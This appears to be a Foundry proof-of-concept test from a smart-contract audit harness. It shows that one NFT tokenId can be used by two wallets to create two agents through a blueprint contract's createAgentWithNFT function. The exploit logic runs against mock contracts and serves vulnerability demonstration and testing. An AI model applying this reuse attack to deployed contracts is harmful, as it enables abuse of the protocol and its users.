// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_594_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xA11CE);
        address attacker2 = address(0xB0B);
        _attacker(attacker);
        _attacker(attacker2);
        _protocol(address(blueprint));

        nft.mint(attacker, 1);

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(
            pid1, "proposal-1", attacker, "https://example.com", 1
        );
        vm.stopPrank();
        assertTrue(req1 != bytes32(0), "first agent creation failed");

        // Simulate transferring the same NFT tokenId to a second wallet.
        nft.mint(attacker2, 1);

        vm.startPrank(attacker2);
        bytes32 req2 = blueprint.createAgentWithNFT(
            pid2, "proposal-2", attacker2, "https://example.com", 1
        );
        vm.stopPrank();

        assertTrue(req2 != bytes32(0), "NFT tokenId reuse did not create a second agent");
    }
}
